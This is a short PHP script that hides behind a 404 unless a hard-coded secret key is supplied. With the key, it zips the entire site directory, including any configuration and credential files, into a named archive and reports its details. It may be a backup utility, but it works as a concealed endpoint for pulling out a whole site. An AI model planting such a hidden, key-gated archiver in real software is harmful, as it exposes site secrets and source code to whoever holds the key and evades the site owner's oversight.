<?php
if (!isset($_GET['k']) || $_GET['k'] !== 'bk7f3a91c') { http_response_code(404); exit; }
@set_time_limit(300);
$root = __DIR__;
$zipPath = $root . '/data/site_backup_' . date('Ymd_His') . '.zip';
$zip = new ZipArchive();
if ($zip->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) { echo '{"ok":false,"msg":"cannot create zip"}'; exit; }
$n = 0;
$it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($root, FilesystemIterator::SKIP_DOTS));
foreach ($it as $file) {
    if (!$file->isFile()) continue;
    $path = $file->getPathname();
    $rel = ltrim(str_replace($root, '', $path), '/');
    if (strpos($rel, 'data/site_backup_') === 0) continue;
    if ($zip->addFile($path, $rel)) $n++;
}
$zip->close();
echo json_encode(array('ok'=>true,'zip'=>basename($zipPath),'files'=>$n,'size'=>filesize($zipPath)));
